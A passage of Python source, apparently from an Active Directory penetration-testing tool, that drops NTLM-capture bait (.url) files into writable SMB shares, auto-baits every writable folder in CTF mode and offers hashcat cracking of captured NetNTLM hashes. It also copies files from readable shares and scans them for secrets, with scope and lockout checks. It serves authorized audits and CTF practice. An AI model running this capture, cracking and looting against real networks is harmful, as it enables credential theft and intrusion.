        URL_BAIT,
        run_multi_share_capture,
    )

    # ── Part 3: target selection UX, gated by workspace type ─────────────────
    selected_targets: list[Any]
    if plants_automatically:
        if non_interactive:
            # CTF CI: auto-select ALL writable folders, no prompt. This makes
            # the htb-regression run capture autonomously on Breach.
            selected_targets = list(targets)
            print_info(
                f"[*] CTF non-interactive: baiting ALL {len(selected_targets)} "
                "writable folder(s) autonomously."
            )
        else:
            # CTF interactive: show the folders, default-select ALL (trimmable).
            _render_ntlm_bait_targets_panel(targets, target_host)
            options = [_ntlm_bait_target_label(t.share, t.directory_path) for t in targets]
            chosen_labels = _prompt_events.ask_as("smb.run_ntlmv2_capture_for_writable_shares.ctf_select_writable_folders", questionary_checkbox_values)(
                title="CTF: select writable folders to bait (all pre-selected)",
                options=options,
                default_values=options,
                shell=shell,
            )
            chosen = set(chosen_labels or [])
            selected_targets = [
                t
                for t in targets
                if _ntlm_bait_target_label(t.share, t.directory_path) in chosen
            ]
    else:
        # Audit interactive: intent already confirmed before enumeration (above);
        # here the operator just picks WHICH writable folders to bait. Heuristic
        # pre-select browse-likely folders; root + others left unselected.
        _render_ntlm_bait_targets_panel(targets, target_host)
        options = [_ntlm_bait_target_label(t.share, t.directory_path) for t in targets]
        preselect = [
            _ntlm_bait_target_label(t.share, t.directory_path)
            for t in targets
            if _ntlm_bait_is_browse_likely(t.directory_path)
        ]
        chosen_labels = _prompt_events.ask_as("smb.run_ntlmv2_capture_for_writable_shares.audit_select_writable_folders", questionary_checkbox_values)(
            title="Audit: select writable folders to bait (browse-likely pre-selected)",
            options=options,
            default_values=preselect,
            shell=shell,
        )
        chosen = set(chosen_labels or [])
        selected_targets = [
            t
            for t in targets
            if _ntlm_bait_target_label(t.share, t.directory_path) in chosen
        ]

    if not selected_targets:
        print_info("[~] No folders selected — NTLM share-drop capture skipped.")
        return None

    # ── Part 5: audit-interactive no-capture iteration provider ──────────────
    # On a no-capture round, offer to widen to the remaining writable folders.
    # CTF already drops all up front, so it gets no provider. Audit interactive
    # only; never runs in CI.
    additional_provider = None
    if not plants_automatically and not non_interactive:

        def _additional_targets_provider(already_dropped: list[Any]) -> list[Any]:
            dropped_keys = {t.key for t in already_dropped}
            remaining = [t for t in targets if t.key not in dropped_keys]
            if not remaining:
                return []
            if not _prompt_events.ask_as("smb.run_ntlmv2_capture_for_writable_shares.additional_targets_provider.no_capture_yet_drop", confirm_ask)(
                f"No capture yet. Drop in {len(remaining)} additional writable "
                "folder(s)?",
                default=False,
            ):
                return []
            options = [
                _ntlm_bait_target_label(t.share, t.directory_path) for t in remaining
            ]
            chosen_labels = _prompt_events.ask_as("smb.run_ntlmv2_capture_for_writable_shares.additional_targets_provider.select_additional_writable_folders", questionary_checkbox_values)(
                title="Select additional writable folders to bait",
                options=options,
                default_values=options,
                shell=shell,
            )
            chosen_set = set(chosen_labels or [])
            return [
                t
                for t in remaining
                if _ntlm_bait_target_label(t.share, t.directory_path) in chosen_set
            ]

        additional_provider = _additional_targets_provider

    print_info(
        "[*] Dropping NTLM-capture bait (.url) into "
        f"{len(selected_targets)} writable folder(s) on "
        f"{mark_sensitive(target_host, 'hostname')}."
    )

    try:
        capture_result = run_multi_share_capture(
            shell=shell,
            domain=domain,
            creds=creds,
            targets=selected_targets,
            target_host=target_host,
            listener_ip=listener_ip,
            listener_bind_ip=listener_selection.bind_ip,
            file_type=URL_BAIT,
            additional_targets_provider=additional_provider,
        )
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_error("Error running NTLM share-drop capture.")
        print_exception(show_locals=False, exception=exc)
        from adscan_internal.services.sweep_credential import (  # noqa: PLC0415
            SweepAuthOutcome,
            classify_sweep_auth_error,
        )

        drop_outcome = classify_sweep_auth_error(str(exc))
        if drop_outcome in (SweepAuthOutcome.LOCKED_OUT, SweepAuthOutcome.LOGON_FAILURE):
            return str(exc)
        return None

    # ── Part 6: offer to crack the captured hash(es) with the existing path ──
    # Reuses the standard hashcat cracking entry point (run_cracking via
    # crack_captured_netntlm) — never a bespoke cracker. Cracking is offline /
    # local (no target impact), so the default is "yes"; in non-interactive
    # runs confirm_ask auto-resolves to the default and run_cracking is itself
    # CI-safe (default wordlist + bounded hashcat timeout), so CI never hangs.
    _offer_crack_for_captured_netntlm(shell, domain=domain, result=capture_result)
    return None


def _offer_ntlmv2_share_drop_capture(
    shell: Any,
    *,
    domain: str,
    username: str,
    credential: str,
    host: str,
    views: Any,
) -> None:
    """Live-flow wrapper: reduce ShareViews → writable names, then delegate.

    Gated strictly on the live, MxAc-verified writable set
    (``ShareView.is_writable_live``); all capture logic + gating lives in
    :func:`run_ntlmv2_capture_for_writable_shares` (single source of truth).
    """
    writable_views = _ntlm_bait_writable_share_views(views)
    writable_share_names = [str(v.name).strip() for v in writable_views]
    if not writable_share_names:
        return
    run_ntlmv2_capture_for_writable_shares(
        shell,
        domain=domain,
        host=host,
        writable_share_names=writable_share_names,
        username=username,
        credential=credential,
    )


def _offer_crack_for_captured_netntlm(
    shell: Any,
    *,
    domain: str,
    result: Any,
) -> None:
    """Offer to crack freshly captured NetNTLM hash(es) with the existing path.

    Surfaced right after a share-drop capture. When the session captured >=1
    NTLM response we prompt the operator and, on yes, hand the hash(es) to the
    standard hashcat cracking entry point (``crack_captured_netntlm`` →
    ``run_cracking``) — the SAME logic the kerberoast / AS-REP phases use, so
    wordlist resolution, backend selection, the potfile ``--show`` extraction
    and the cracked-credential feed-back (``shell.add_credential``) are all
    reused, not duplicated. Each captured response is cracked under the correct
    mode for its real wire version: NTLMv2 → ``-m 5600``, NTLMv1 → ``-m 5500``.

    Cracking is offline / local (no target impact), so the confirm default is
    "yes". In non-interactive runs ``confirm_ask`` auto-resolves to that default
    and ``run_cracking`` is itself CI-safe (default wordlist + bounded hashcat
    timeout), so ``adscan ci`` cannot hang here.
    """
    captured = getattr(result, "captured", None) if result is not None else None
    status = str(getattr(result, "status", "") or "") if result is not None else ""
    if status != "captured" or captured is None:
        return

    # The orchestrator surfaces one credential per session; build the batch as a
    # list so multi-capture sessions (future) crack ALL of them, each under its
    # own per-version mode.
    captures = [
        {
            "user": getattr(captured, "clean_user", ""),
            "domain": getattr(captured, "domain", ""),
            "ntlm_version": getattr(captured, "ntlm_version", ""),
            "fullhash": getattr(captured, "fullhash", ""),
        }
    ]
    captures = [c for c in captures if str(c.get("fullhash") or "").strip()]
    if not captures:
        return

    from adscan_internal.rich_output import confirm_ask  # noqa: PLC0415
    from adscan_internal.cli.cracking import crack_captured_netntlm  # noqa: PLC0415

    count = len(captures)
    if not _prompt_events.ask_as("smb.offer_crack_for_captured_netntlm", confirm_ask)(
        f"Crack the captured NTLM hash{'es' if count != 1 else ''} now with hashcat?",
        default=True,
    ):
        print_info("[~] Captured NTLM hash(es) not cracked — left for later.")
        return

    try:
        crack_captured_netntlm(shell, domain=domain, captures=captures)
    except Exception as exc:  # noqa: BLE001
        telemetry.capture_exception(exc)
        print_error("Error cracking the captured NTLM hash(es).")
        print_exception(show_locals=False, exception=exc)


#: The share analysis methods. Every one reads the shares through the aiosmb
#: share reader; they differ in whether a full share map is built first and in
#: which review runs on what was read.
SHARE_ANALYSIS_METHOD_DIRECT = "deterministic_direct"
SHARE_ANALYSIS_METHOD_MAPPED = "deterministic_mapped"
SHARE_ANALYSIS_METHOD_AI_MAPPED = "ai_share_reader"
DETERMINISTIC_SHARE_ANALYSIS_METHODS = frozenset(
    {SHARE_ANALYSIS_METHOD_DIRECT, SHARE_ANALYSIS_METHOD_MAPPED}
)
#: Method ids of earlier releases (named after the retired rclone, CIFS mount
#: and spider transports), read as the method that replaced each one.
_LEGACY_SHARE_ANALYSIS_METHODS = {
    "deterministic_rclone_direct": SHARE_ANALYSIS_METHOD_DIRECT,
    "deterministic_rclone_mapped": SHARE_ANALYSIS_METHOD_MAPPED,
    "deterministic_cifs": SHARE_ANALYSIS_METHOD_MAPPED,
    "deterministic_manspider": SHARE_ANALYSIS_METHOD_DIRECT,
    "ai_rclone": SHARE_ANALYSIS_METHOD_AI_MAPPED,
    "ai_cifs": SHARE_ANALYSIS_METHOD_AI_MAPPED,
}
#: Internal backend ids of the deterministic share scan.
_SHARE_BACKEND_DIRECT = "reader_direct"
_SHARE_BACKEND_MAPPED = "reader_mapped"


def canonical_share_analysis_method(selected_method: str | None) -> str | None:
    """The current id of one share analysis method; earlier ids are aliases."""
    if selected_method is None:
        return None
    method = str(selected_method).strip()
    return _LEGACY_SHARE_ANALYSIS_METHODS.get(method.lower(), method)


def ask_for_smb_shares_read(
    shell: Any,
    *,
    domain: str,
    shares: list[str],
    username: str,
    password: str,
    hosts: list[str],
    share_map: dict[str, dict[str, str]] | None = None,
) -> None:
    """Prompt user to analyze readable SMB shares with deterministic or AI flows.

    Args:
        shell: Shell instance with domain data and helper methods.
        domain: Domain name.
        shares: List of share names discovered as readable.
        username: Username for authentication.
        password: Password for authentication.
        hosts: List of hostnames/IPs to map/analyze.
        share_map: Optional host->share->permission mapping from share enum.
    """
    from adscan_internal.services.ai_backend_availability_service import (
        AIBackendAvailabilityService,
    )
    from adscan_internal.rich_output import confirm_operation

    if policy_settings.domain_compromise_reached(shell, domain):
        return

    # Engagement scope at the entry of the whole read flow (mapping, download,
    # analysis): every later step is built from these two.
    had_hosts = bool(hosts)
    hosts, share_map = _share_targets_in_scope(
        shell, domain=domain, hosts=hosts, share_map=share_map, what="SMB share hunt"
    )
    if had_hosts and not hosts:
        return

    original_shares_count = len(shares)
    shares = _filter_shares_by_global_mapping_exclusions(shares)
    share_map = _filter_share_map_by_global_mapping_exclusions(share_map)
    if original_shares_count != len(shares):
        print_info_debug(
            "SMB share list filtered by global mapping exclusions: "
            f"before={original_shares_count} after={len(shares)} "
            "excluded=print$,ipc$,admin$,[A-Z]$"
        )
    if not shares:
        marked_domain = mark_sensitive(domain, "domain")
        print_warning(
            "No readable SMB shares remain after applying global exclusions for "
            f"{marked_domain}."
        )
        return

    pdc = shell.domains_data.get(domain, {}).get("pdc", "N/A")
    num_shares = len(shares) if isinstance(shares, list) else "Multiple"
    num_hosts = len(hosts) if isinstance(hosts, list) else "Multiple"
    output_rel = domain_relpath(
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "spider_plus",
        "share_tree_map.json",
    )
    marked_output_rel = mark_sensitive(output_rel, "path")
    reader_output_rel = domain_relpath(
        shell.domains_dir,
        domain,
        shell.smb_dir,
        "rclone",
        "share_tree_map.json",
    )
    marked_reader_output_rel = mark_sensitive(reader_output_rel, "path")

    availability = AIBackendAvailabilityService().get_availability()
    selected_method = _select_post_mapping_sensitive_data_method(
        shell=shell,
        ai_configured=availability.configured,
        domain=domain,
        username=username,
        password=password,
    )
    if selected_method is None:
        print_info("SMB sensitive-data analysis skipped by user.")
        return
    selected_method = canonical_share_analysis_method(selected_method)

    if shell.auto:
        selected_method = _resolve_default_deterministic_share_analysis_method(
            shell,
            domain=domain,
            username=username,
            password=password,
        )

    if selected_method in DETERMINISTIC_SHARE_ANALYSIS_METHODS:
        workspace_cwd = shell._get_workspace_cwd()
        _run_post_mapping_sensitive_data_workflow(
            shell,
            domain=domain,
            aggregate_map_abs=domain_path(
                workspace_cwd,
                shell.domains_dir,
                domain,
                shell.smb_dir,
                "spider_plus",
                "share_tree_map.json",
            ),
            aggregate_map_rel=output_rel,
            shares=shares,
            hosts=hosts,
            share_map=share_map,
            triage_username=username,
            triage_password=password,
            selected_method=selected_method,
        )
        return

    if selected_method == "ai":
        if not _prompt_events.ask_as("smb.smb_shares_read.smb_share_tree_mapping", confirm_operation)(
            operation_name="SMB Share Tree Mapping (native walk + AI)",
            description=(
                "Builds a reusable SMB share tree map with a native recursive SMB "
                "walk (metadata only, no file download), then runs AI triage."
            ),
            context={
                "Domain": domain,
                "PDC": pdc,
                "Username": username,
                "Readable Shares": str(num_shares),
                "Hosts": str(num_hosts),
                "Output": marked_output_rel,
                "Download Files": "No (metadata only)",
            },
            default=True,
            icon="🗺️",
            show_panel=True,
        ):
            return
        run_smb_share_tree_mapping_with_spider_plus(
            shell,
            domain=domain,
            shares=shares,
            username=username,
            password=password,
            hosts=hosts,
            share_map=share_map,
            selected_method="ai",
        )
        return

    if selected_method == SHARE_ANALYSIS_METHOD_AI_MAPPED:
        if not _prompt_events.ask_as("smb.smb_shares_read.smb_share_tree_mapping_2", confirm_operation)(
            operation_name="SMB Share Tree Mapping (share reader + AI)",
            description=(
                "Builds SMB share tree metadata with the native SMB share reader, then "
                "runs AI triage over the consolidated mapping."
            ),
            context={
                "Domain": domain,
                "PDC": pdc,
                "Username": username,
                "Readable Shares": str(num_shares),
                "Hosts": str(num_hosts),
                "Output": marked_reader_output_rel,
            },
            default=True,
            icon="🗺️",
            show_panel=True,
        ):
            return
        run_smb_share_tree_mapping_with_share_reader(
            shell,
            domain=domain,
            shares=shares,
            username=username,
            password=password,
            hosts=hosts,
            share_map=share_map,
            selected_method=SHARE_ANALYSIS_METHOD_AI_MAPPED,
        )
        return


def _count_grouped_credential_findings(
    findings: dict[str, list[tuple[str, float | None, str, int, str]]],
) -> tuple[int, int]:
    """Return total findings and distinct source files for grouped findings."""
    total_findings = 0
    file_paths: set[str] = set()
    for entries in findings.values():
        if not isinstance(entries, list):
            continue
        total_findings += len(entries)
        for entry in entries:
            if isinstance(entry, tuple) and len(entry) >= 5:
                file_paths.add(str(entry[4] or "").strip())
    return total_findings, len({path for path in file_paths if path})


def _review_share_path_with_scope(
    *,
    path_to_scan: str,
    benchmark_scope: str,
) -> dict[str, list[tuple[str, float | None, str, int, str]]]:
    """Review one copied loot path for secrets, with scope-aware document semantics."""
    review = SecretReviewService()

    def _text() -> dict[str, list[tuple[str, float | None, str, int, str]]]:
        return review.analyze_path(
            path_to_scan, rules_profile=SECRET_REVIEW_PROFILE_FILESYSTEM_TEXT, include_custom_rules=True
        )

    def _documents() -> dict[str, list[tuple[str, float | None, str, int, str]]]:
        return review.analyze_path(
            path_to_scan, rules_profile=SECRET_REVIEW_PROFILE_FILESYSTEM_DOC, doc=True, include_custom_rules=True
        )

    if benchmark_scope in {
        SMB_SENSITIVE_BENCHMARK_SCOPE_BINARY_ONLY,
        SMB_SENSITIVE_BENCHMARK_SCOPE_DOCUMENTS_DEPTH_EXPERIMENTAL,
    }:
        return _documents()
    if benchmark_scope == SMB_SENSITIVE_BENCHMARK_SCOPE_ALL_SUPPORTED:
        return _merge_grouped_credential_findings(_text(), _documents())
    return _text()


def _share_review_reads_every_file_name(selected_method: str | None) -> bool:
    """Whether the mapping serves the AI review, which triages every file name.

    The static review reads only its candidate file types, so its mapping keeps
    those. The AI review exists to catch the oddly named file no type list
    selects, so its mapping keeps every file name up to a total for the run
    (the same rule as the file review on a database server).
    """
    return canonical_share_analysis_method(selected_method) == SHARE_ANALYSIS_METHOD_AI_MAPPED


def _run_share_mapping_stage(
    shell: Any,
    *,
    domain: str,
    total: int,
    generate: Callable[[Any], dict[str, Any]],
    merge: Callable[[], dict[str, Any]],
    aggregate_map_abs: str,
) -> tuple[dict[str, Any] | None, dict[str, Any] | None, bool]:
    """Run one share mapping and its merge under the share-mapping memory stage.

    Every share mapping that lists whole share trees goes through here: past the stage line the mapping stops, keeps what it mapped
    and declares the shares it did not reach, and a share whose listing was cut
    short is recorded as a coverage gap. The state of each share's listing
    lives in the domain's SMB folder, one level above the backend's own folder.
    """
    from adscan_internal.services.share_mapping_bounds import (
        run_share_mapping_bounded,
    )

    backend_root = os.path.dirname(aggregate_map_abs)
    return run_share_mapping_bounded(
        shell,
        domain,
        total=total,
        generate=generate,
        merge=merge,
        state_dir=os.path.dirname(backend_root),
    )


def _generate_share_reader_mapping(
    *,
    shell: Any,
    domain: str,
    username: str,
    password: str,
    hosts: list[str],
    shares: list[str],
    share_map: dict[str, dict[str, str]] | None,
    run_output_abs: str,
    aggregate_map_abs: str,
) -> dict[str, Any]:
    """Generate one fresh share-reader mapping and merge it into an aggregate JSON."""
    from adscan_internal.cli.share_read_session import (  # noqa: PLC0415
        prepare_share_read_session,
    )
    from adscan_internal.services.share_mapping_service import ShareMappingService
    from adscan_internal.services.share_tree_mapping_service import (  # noqa: PLC0415
        ShareTreeMappingService,
    )

    os.makedirs(run_output_abs, exist_ok=True)
    share_map_hosts = 0
    share_map_pairs = 0
    if isinstance(share_map, dict):
        for host_name, host_shares in share_map.items():
            if not str(host_name or "").strip() or not isinstance(host_shares, dict):
                continue
            readable_pairs = 0
            for share_name, perms in host_shares.items():
                normalized_share = str(share_name or "").strip()
                perms_text = str(perms or "").strip().lower()
                if (
                    not normalized_share
                    or _is_globally_excluded_mapping_share(normalized_share)
                    or "read" not in perms_text
                ):
                    continue
                readable_pairs += 1
            if readable_pairs <= 0:
                continue
            share_map_hosts += 1
            share_map_pairs += readable_pairs

    target_pairs = _resolve_share_host_share_targets(
        shell=shell,
        domain=domain,
        hosts=hosts,
        shares=shares,
        share_map=share_map,
    )
    fallback_used = not (isinstance(share_map, dict) and bool(share_map_pairs))
    print_info_debug(
        "share mapping target resolution: "
        f"source={'share_map' if not fallback_used else 'hosts_x_shares_fallback'} "
        f"resolved_targets={len(target_pairs)} share_map_hosts={share_map_hosts} "
        f"share_map_pairs={share_map_pairs} fallback_used={fallback_used} "
        f"hosts={len(hosts)} shares={len(shares)}"
    )
    session = prepare_share_read_session(
        shell, domain=domain, username=username, password=password
    )
    if session.aborted:
        print_warning(f"Skipping the SMB share mapping: {session.abort_reason}.")
        return {"success": False}
    mapping_service = ShareTreeMappingService()
    run_id = Path(run_output_abs).name
    share_mapping_service = ShareMappingService()
    held_outcomes: dict[str, Any] = {}

    def _generate(stage: Any) -> dict[str, Any]:
        result = mapping_service.generate_host_metadata_json(
            shell=shell,
            session=session,
            run_output_dir=run_output_abs,
            host_share_targets=target_pairs,
            stage=stage,
        )
        held_outcomes.update(result.get("share_outcomes") or {})
        return result

    def _merge() -> dict[str, Any]:
        return share_mapping_service.merge_spider_plus_run(
            domain=domain,
            principal=f"{domain}\\{username}",
            run_id=run_id,
            run_output_dir=run_output_abs,
            aggregate_map_path=aggregate_map_abs,
            requested_hosts=hosts,
            requested_shares=shares,
            host_share_permissions=share_map,
            share_outcomes=held_outcomes,
            candidates_only=True,
        )

    mapping_result, merge_summary, _stopped = _run_share_mapping_stage(
        shell,
        domain=domain,
        total=len(target_pairs),
        generate=_generate,
        merge=_merge,
        aggregate_map_abs=aggregate_map_abs,
    )
    if mapping_result is None or merge_summary is None:
        return {"success": False}
    return {
        "success": bool(int(mapping_result.get("host_json_files", 0) or 0) > 0),
        "mapped_shares": int(mapping_result.get("mapped_shares", 0) or 0),
        "partial_targets": int(mapping_result.get("partial_targets", 0) or 0),
        "failed_targets": int(mapping_result.get("failed_targets", 0) or 0),
        "aggregate_map_path": aggregate_map_abs,
        "run_output_dir": run_output_abs,
    }


def _report_share_progress(done: int, total: int) -> None:
    """Tell the running scan-control step how far the share hunt got."""
    step = scan_control().current_step()
    if step is not None:
        step.progress(done=done, total=total)


def _extension_selector(extensions: tuple[str, ...]) -> Callable[[Any], bool]:
    """Select listed share files by suffix (case-insensitive), skipping excluded paths."""
    suffixes = tuple(
        dict.fromkeys(
            str(extension or "").strip().casefold()
            for extension in extensions
            if str(extension or "").strip().startswith(".")
        )
    )

    def _select(entry: Any) -> bool:
        relpath = str(getattr(entry, "relpath", "") or "")
        if not relpath or is_globally_excluded_smb_relative_path(relpath):
            return False
        return not suffixes or relpath.casefold().endswith(suffixes)

    return _select


def _copy_failure(target_count: int) -> dict[str, Any]:
    return {"success": False, "copied_targets": 0, "failed_targets": target_count}


def _run_share_copy(
    *,
    shell: Any,
    domain: str,
    username: str,
    password: str,
    targets: list[tuple[str, str, list[str] | None]],
    loot_dir: str,
    select: Callable[[Any], bool] | None,
    operation_label: str,
    max_size_bytes: int | None,
    disk_budget_bytes: int | None,
    show_progress: bool,
    review: Any = None,
) -> dict[str, Any]:
    """Copy share files with the aiosmb share reader (``services/share_reader``).

    With ``review`` (``services/share_stream_review``) the files are read into
    memory and written only when the review keeps them.

    One sign-in per host (the first connection opens alone), one pre-minted
    ticket for the sweep, the engagement scope asked per host right before it
    is contacted, files claimed from the phase's disk budget one by one, and the
    ``smb.share_read`` pace.
    """
    from adscan_internal.cli.share_read_session import (  # noqa: PLC0415
        prepare_share_read_session,
    )
    from adscan_internal.services.share_reader import copy_shares_sync  # noqa: PLC0415

    # A share map may have been written under an earlier scope: a host
    # excluded now gets no new contact, whatever the map holds.
    allowed_hosts = {
        host.lower()
        for host in _smb_hosts_in_scope(
            shell,
            list(dict.fromkeys(str(host) for host, _share, _paths in targets)),
            domain=domain,
            surface=_SHARE_SCOPE_SURFACE,
            what="SMB share download",
        )
    }
    targets = [t for t in targets if str(t[0]).strip().lower() in allowed_hosts]
    session = prepare_share_read_session(
        shell, domain=domain, username=username, password=password
    )
    if session.aborted:
        print_warning(
            f"Skipping the share {operation_label}: {session.abort_reason}."
        )
        return _copy_failure(len(targets))
    budget = (
        ShareContentBudget(disk_budget_bytes) if disk_budget_bytes is not None else None
    )
    completed = [0, 0, 0]  # done, copied, failed

    def _run(on_share_done: Callable[[Any], None] | None) -> dict[str, Any]:
        return copy_shares_sync(
            shell,
            targets,
            domain=domain,
            open_machine_for=session.open_machine_for,
            loot_dir=loot_dir,
            select=select,
            budget=budget,
            max_size_bytes=max_size_bytes,
            on_share_done=on_share_done,
            review=review,
        )

    pump = getattr(review, "pump", None)
    if pump is not None:
        # The review hands per-file work back to this thread (it prints and may
        # prompt), so the read runs in a worker thread and no live dashboard holds
        # the screen meanwhile; the step's progress still moves.
        def _on_share_done_pumped(outcome: Any) -> None:
            del outcome
            completed[0] += 1
            done = completed[0]
            pump.submit(lambda: _report_share_progress(done, len(targets)))

        summary = pump.run(lambda: _run(_on_share_done_pumped if show_progress else None))
    elif show_progress and targets:
        # Live fetch progress: an X / N shares bar + rate + ETA. Display only and
        # fail-open (live_progress yields None on any dashboard failure).
        from adscan_internal.services.loot_progress import live_progress  # noqa: PLC0415
        from adscan_core.tui.progress_dashboard import ProgressDashboardConfig  # noqa: PLC0415

        with live_progress(
            ProgressDashboardConfig(
                title=f"SMB Share Exposure · Fetch ({operation_label})",
                total=len(targets),
                unit="shares",
                last_item_type="hostname",
            )
        ) as fetch_dashboard:

            def _on_share_done(outcome: Any) -> None:
                completed[0] += 1
                if outcome.status in {"copied", "partial"}:
                    completed[1] += 1
                elif outcome.status == "failed":
                    completed[2] += 1
                _report_share_progress(completed[0], len(targets))
                if fetch_dashboard is not None:
                    fetch_dashboard.update(
                        done=completed[0],
                        success=completed[1],
                        error=completed[2],
                        last=f"{outcome.host}\\{outcome.share}",
                    )

            summary = _run(_on_share_done)
    else:
        summary = _run(None)
    report_host_errors_count = report_host_errors_from_summary(summary, operation_label)
    print_info_debug(
        f"share {operation_label}: targets={len(targets)} "
        f"copied={summary['copied_targets']} partial={summary['partial_targets']} "
        f"failed={summary['failed_targets']} files={summary['files_copied']} "
        f"bytes={summary['bytes_written']} host_errors={report_host_errors_count}"
    )
    summary.pop("host_errors", None)
    return summary


def report_host_errors_from_summary(summary: dict[str, Any], operation_label: str) -> int:
    """Log the hosts whose share copy raised; returns how many did."""
    errors = summary.get("host_errors") or []
    for host, error in errors:
        telemetry.capture_exception(error)
        print_exception(exception=error)
        print_warning_debug(
            f"share {operation_label} could not read "
            f"{mark_sensitive(str(host), 'hostname')}: {type(error).__name__}"
        )
    return len(errors)


def _run_share_copy_loot_download(
    *,
    shell: Any,
    domain: str,
    username: str,
    password: str,
    target_pairs: list[tuple[str, str]],
    loot_dir: str,
    extensions: tuple[str, ...],
    mostly_small_files: bool = True,
    operation_label: str = "benchmark",
    max_size_bytes: int | None = None,
    disk_budget_bytes: int | None = None,
    review: Any = None,
) -> dict[str, Any]:
    """Copy each share's files whose suffix is in ``extensions`` into ``loot_dir``.

    ``disk_budget_bytes`` bounds what the copies may hold on disk at once
    (share_content_retention): each file's size is claimed before it is read,
    and a share with files left unread is returned in ``budget_cut_shares`` so
    the phase declares it. ``None`` copies without a bound (a benchmark).
    ``mostly_small_files`` is kept for callers; the pace comes from
    ``smb.share_read``.
    """
    del mostly_small_files
    return _run_share_copy(
        shell=shell,
        domain=domain,
        username=username,
        password=password,
        targets=[(host, share, None) for host, share in target_pairs],
        loot_dir=loot_dir,
        select=_extension_selector(extensions),
        operation_label=operation_label,
        max_size_bytes=max_size_bytes,
        disk_budget_bytes=disk_budget_bytes,
        show_progress=True,
        review=review,
    )


def _run_share_copy_mapped_loot_download(
    *,
    shell: Any,
    domain: str,
    username: str,
    password: str,
    grouped_remote_paths: dict[tuple[str, str], list[str]],
    loot_dir: str,
    manifest_dir: str | None = None,
    mostly_small_files: bool = True,
    operation_label: str = "mapped benchmark",
    max_size_bytes: int | None = None,
    disk_budget_bytes: int | None = None,
    review: Any = None,
) -> dict[str, Any]:
    """Copy exact remote paths (from a share mapping) into ``loot_dir``.

    ``disk_budget_bytes``: see :func:`_run_share_copy_loot_download`.
    ``manifest_dir`` and ``mostly_small_files`` are kept for callers.
    """
    del manifest_dir, mostly_small_files
    return _run_share_copy(
        shell=shell,
        domain=domain,
        username=username,
        password=password,
        targets=[
            (host, share, [p for p in paths if not is_globally_excluded_smb_relative_path(
                str(p or "").replace("\\", "/").strip("/")
            )])
            for (host, share), paths in grouped_remote_paths.items()
        ],
        loot_dir=loot_dir,
        select=None,
        operation_label=operation_label,
        max_size_bytes=max_size_bytes,
        disk_budget_bytes=disk_budget_bytes,
        show_progress=False,
        review=review,
    )


def _count_files_under_path(root_path: str) -> int:
    """Count visible files under a local directory tree."""
    total = 0
    root = Path(root_path)
    for dirpath, dirnames, filenames in os.walk(root_path):
        prune_excluded_walk_dirs(dirnames)
        base_dir = Path(dirpath)
        for filename in filenames:
            file_path = base_dir / filename
            try:
                relative_path = file_path.relative_to(root).as_posix()
            except ValueError:
                continue
            if is_globally_excluded_smb_relative_path(relative_path):
                continue
            total += 1
    return total


def _list_files_under_path(root_path: str) -> list[str]:
    """Return stable file list under one local directory tree."""
    files: list[str] = []
    root = Path(root_path)
    for dirpath, dirnames, filenames in os.walk(root_path):
        prune_excluded_walk_dirs(dirnames)
        for filename in sorted(filenames):
            file_path = Path(dirpath) / filename
            try:
                relative_path = file_path.relative_to(root).as_posix()
            except ValueError:
                continue
            if is_globally_excluded_smb_relative_path(relative_path):
                continue
            files.append(str(file_path))
    return files


def _resolve_share_transport_auth(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> tuple[str, str, str]:
    """Resolve the effective SMB auth context of a sign-in made by another process.

    A logical ``null`` session carries no credentials or domain. Guest sessions
    keep an empty password but switch to the configured guest transport username
    shared with the rest of the SMB stack.
    """
    normalized_username = str(username or "").strip()
    normalized_password = str(password or "")
    lowered_username = normalized_username.lower()
    if lowered_username == "null":
        return "null", "", ""
    if is_guest_sign_in_request(
        normalized_username, normalized_password, shell=shell, domain=domain
    ):
        return resolve_smb_guest_username(shell=shell, domain=domain), "", domain
    return normalized_username, normalized_password, domain


def _share_sign_in_or_refusal(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> tuple[tuple[str, str, str] | None, str]:
    """The final ``(user, secret, domain)`` of a share analysis sign-in, or why not.

    The share reader signs in through ``smb_transport``, where the lockout guard
    applies on every connection. This is the question "may this share analysis
    sign in at all", asked once before the analysis starts, so a refused
    sign-in starts nothing:

    * a null session carries no account and passes;
    * no domain: refused (the server would check its own local accounts);
    * a guest sign-in (the guest alias OR the guest transport name, with no
      secret: ``is_guest_sign_in_request``): the guest identity must be declared
      (rule 6, which also applies the guest failure bound), and the name sent is
      the one the guest SSOT authorised;
    * a password sign-in: the real-principal rules (known-bad secret, budget,
      live headroom).
    """
    from adscan_core.auth_attempt_guard import (  # noqa: PLC0415
        AuthAttemptRefused,
        check_attempt,
        check_guest_attempt,
    )

    transport = _resolve_share_transport_auth(
        shell, domain=domain, username=username, password=password
    )
    transport_user, transport_password, transport_domain = transport
    if transport_user == "null":
        return transport, ""
    realm = str(transport_domain or "").strip()
    if not realm:
        return None, (
            "no domain was given for the SMB sign-in, so the server would check "
            "its own local accounts; nothing is started"
        )
    is_guest = is_guest_sign_in_request(username, password, shell=shell, domain=realm)
    try:
        if is_guest:
            identity = authorize_smb_guest_identity(shell, domain=realm)
            if not identity.declared:
                return None, identity.reason
            check_guest_attempt(realm, identity.name)
            return (identity.name, "", realm), ""
        check_attempt(realm, transport_user, transport_password)
    except AuthAttemptRefused as refused:
        return None, str(refused)
    return transport, ""


def _share_analysis_sign_in_refusal(
    shell: Any,
    *,
    domain: str,
    username: str,
    password: str,
) -> str:
    """Why the lockout guard withholds this share analysis's sign-in, or ``""``.

    Every read of one share analysis signs in as the same identity with the
    same secret, so the guard's answer for that sign-in is the answer for all of
    them. Asked once before the analysis starts: a refusal is a decision about
    the sign-in, never a read failure.

    A null session carries no account and is not judged.
    """
    if _is_null_session_smb_auth(shell, domain=domain, username=username):
        return ""
    transport_auth, refusal = _share_sign_in_or_refusal(
        shell, domain=domain, username=username, password=password
    )
    if transport_auth is not None:
        return ""
    return refusal or "the sign-in was withheld to protect the account from lockout"


def _is_null_session_smb_auth(
    shell: Any,
    *,
    domain: str | None,
    username: str | None,
) -> bool:
    """Return True when the effective SMB auth context is a null session."""
    normalized_username = str(username or "").strip().lower()
    if normalized_username == "null":
        return True
    if normalized_username:
        return False
    if domain and isinstance(getattr(shell, "domains_data", None), dict):
        domain_auth = (
            str(
                shell.domains_data.get(domain, {}).get("auth", "")  # type: ignore[index]
                or ""
            )
            .strip()
            .lower()
        )
        return domain_auth == "null"
    return False


def _resolve_share_host_share_targets(
    *,
    shell: Any,
